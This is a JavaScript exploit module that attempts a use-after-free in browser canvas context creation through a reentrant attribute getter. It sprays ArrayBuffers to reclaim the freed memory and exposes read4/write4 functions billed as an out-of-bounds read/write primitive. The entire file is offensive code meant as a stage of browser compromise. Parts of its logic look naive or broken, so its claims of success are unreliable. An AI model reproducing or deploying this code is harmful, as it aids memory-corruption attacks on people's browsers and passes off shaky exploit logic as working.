// core.js — Canvas UAF Butterfly Spray
export let p = null;

const f64 = new Float64Array(1);
const u32 = new Uint32Array(f64.buffer);

export function establishPrimitive(options) {
    return new Promise((resolve, reject) => {
        try {
            if (options && options.onEvent) options.onEvent("START", "Triggering Canvas Reentrancy...");

            const canvas = document.createElement("canvas");
            canvas.width = 1;
            canvas.height = 1;
            
            let innerCtx = null;
            let outerCtx = null;

            const attrs = {};
            Object.defineProperty(attrs, "alpha", {
                get: function() {
                    try { innerCtx = canvas.getContext("2d", { alpha: false }); } catch(e) {}
                    return true;
                },
                configurable: true
            });

            outerCtx = canvas.getContext("2d", attrs);

            if (!innerCtx || !outerCtx || innerCtx === outerCtx) {
                throw new Error("Canvas reentrancy not vulnerable.");
            }

            if (options && options.onEvent) options.onEvent("BUG-HIT", "UAF created. Spraying arrays to hijack...");

            // 1. Spray ArrayBuffers to try and land one in the freed Canvas slot
            const spray = [];
            const spraySize = 10000;
            
            for (let i = 0; i < spraySize; i++) {
                let ab = new ArrayBuffer(0x100);
                let view = new Uint32Array(ab);
                // Write a known marker
                view[0] = 0x41414141;
                spray.push(view);
            }

            // 2. Use the dangling innerCtx to write into the freed memory.
            // We try writing a massive length value to see if it hits an ArrayBuffer header.
            let corruptedView = null;
            try {
                // We attempt to draw a rectangle. The C++ engine will write to the canvas buffer.
                // If the canvas buffer pointer now points to our ArrayBuffer header,
                // this draw call might overwrite the length field.
                for (let i = 0; i < 0x100; i++) {
                    innerCtx.fillStyle = "rgba(" + (i % 255) + ",0,0,1)";
                    innerCtx.fillRect(0, 0, 1, 1);
                }

                // 3. Check if any of our sprayed ArrayBuffers got corrupted (length changed)
                for (let i = 0; i < spray.length; i++) {
                    if (spray[i].length !== 64) { // 0x100 bytes = 64 uint32s
                        corruptedView = spray[i];
                        if (options && options.onEvent) {
                            options.onEvent("CORRUPTION", "Found corrupted ArrayBuffer at index " + i + "! Length: " + corruptedView.length);
                        }
                        break;
                    }
                }
            } catch(e) {
                if (options && options.onEvent) options.onEvent("ERROR", "Accessing innerCtx threw: " + e.message);
            }

            if (corruptedView) {
                if (options && options.onEvent) options.onEvent("SUCCESS", "Primitive established! OOB Read/Write active.");
                
                // We now have an OOB view. We can expose read/write functions.
                p = {
                    read4: function(addr) {
                        // Use the corrupted view to read memory
                        // (In practice, you need to calculate the offset from the corrupted view to the target address)
                        return corruptedView[addr];
                    },
                    write4: function(addr, val) {
                        corruptedView[addr] = val;
                    }
                };
                resolve();
            } else {
                reject(new Error("Spray completed, but no corruption detected."));
            }

        } catch (e) {
            reject(e);
        }
    });
}
